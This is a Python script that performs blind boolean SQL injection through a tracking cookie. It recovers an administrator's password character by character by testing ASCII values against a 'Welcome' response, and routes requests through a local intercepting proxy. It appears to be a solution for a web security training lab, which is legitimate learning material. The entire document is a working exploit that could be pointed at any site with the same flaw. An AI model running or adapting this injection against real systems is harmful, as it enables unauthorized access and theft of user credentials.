import requests
import sys
import urllib3
import urllib

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}

def sqli_password(url):
    password_extracted = ""
    for i in range(1, 21):
        for j in range(32, 127):
            sqli_payload = "' and (select ascii(substring(password, %s, 1)) from users where username='administrator')='%s'-- -" % (i, j)
            sqli_payload_encoded = urllib.parse.quote(sqli_payload)
            cookie = {'TrackingId' : '20fV4X5xEiN3OATw' + sqli_payload_encoded, 'session' : 'ayHvAyr41jdujI9o9IThY1qxR6dISt2x'}
            r = requests.get(url, cookies=cookie, verify=False, proxies=proxies)
            if "Welcome" not in r.text:
                sys.stdout.write('\r' + password_extracted + chr(j))
                sys.stdout.flush()
            else:
                password_extracted += chr(j)
                sys.stdout.write('\r' + password_extracted)
                sys.stdout.flush()
                break
               

def main():
    if len(sys.argv) != 2:
        print("(+) Usage: %s <url>" % sys.argv[0])
        print("(+) Example: %s http://example.com/login" % sys.argv[0])

    url = sys.argv[1]
    print("(+) Retrieving administrator password...")
    sqli_password(url)


if __name__ == "__main__":
    main()